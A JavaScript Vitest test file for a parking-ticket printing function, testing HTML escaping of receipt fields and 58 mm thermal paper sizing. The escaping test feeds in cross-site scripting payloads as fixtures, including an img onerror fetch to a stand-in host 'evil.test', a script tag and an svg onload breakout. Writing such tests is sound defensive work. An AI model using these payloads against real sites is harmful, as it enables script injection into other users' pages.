import { describe, test, expect, vi, afterEach } from 'vitest';
import { imprimirTicket } from './print.js';

describe('imprimirTicket', () => {
  afterEach(() => { vi.restoreAllMocks(); vi.useRealTimers(); });

  test('escapa los datos del estacionamiento: un nombre con HTML no inyecta scripts en el comprobante', async () => {
    vi.useFakeTimers();
    let html = '';
    const win = { document: { write: t => { html = t; }, open() {}, close() {} }, focus() {}, print() {} };
    vi.spyOn(window, 'open').mockReturnValue(win);

    await imprimirTicket({
      nombreEstacionamiento: '<img src=x onerror="fetch(\'//evil.test\')">Parking',
      direccion: '<script>alert(1)</script>',
      codigo: 'abc"><svg onload=alert(1)>',
      detalle: [['Patente', '<b>AB1234</b>']]
    });

    expect(html).not.toMatch(/<img src=x|<script>|<svg|<b>AB1234/);
    expect(html).toContain('&lt;img src=x onerror=&quot;fetch(&#39;//evil.test&#39;)&quot;&gt;Parking');
    expect(html).toContain('&lt;b&gt;AB1234&lt;/b&gt;');
  });

  test('imprime en papel de 58 mm con el alto real del ticket', async () => {
    vi.useFakeTimers();
    const doc = document.implementation.createHTMLDocument('');
    let html = '';
    const win = {
      document: {
        write: t => { html = t; }, open() {}, close() {},
        createElement: t => doc.createElement(t), head: doc.head,
        body: { getBoundingClientRect: () => ({ height: 384 }) } // 384 px = 101,6 mm
      },
      focus() {}, print: vi.fn()
    };
    vi.spyOn(window, 'open').mockReturnValue(win);

    await imprimirTicket({ nombreEstacionamiento: 'Parking', codigo: 'abc' });
    vi.runAllTimers();

    expect(html).toContain('width: calc(48 * var(--mm))');
    expect(html).not.toContain('100vw');
    expect(doc.head.textContent).toContain('@page { size: 58mm 106mm; margin: 0; }');
    expect(win.print).toHaveBeenCalledOnce();

    await imprimirTicket({ nombreEstacionamiento: 'Parking', codigo: 'abc', termica: true });
    expect(html).toContain('--mm: calc(100vw / 58)');
  });
});
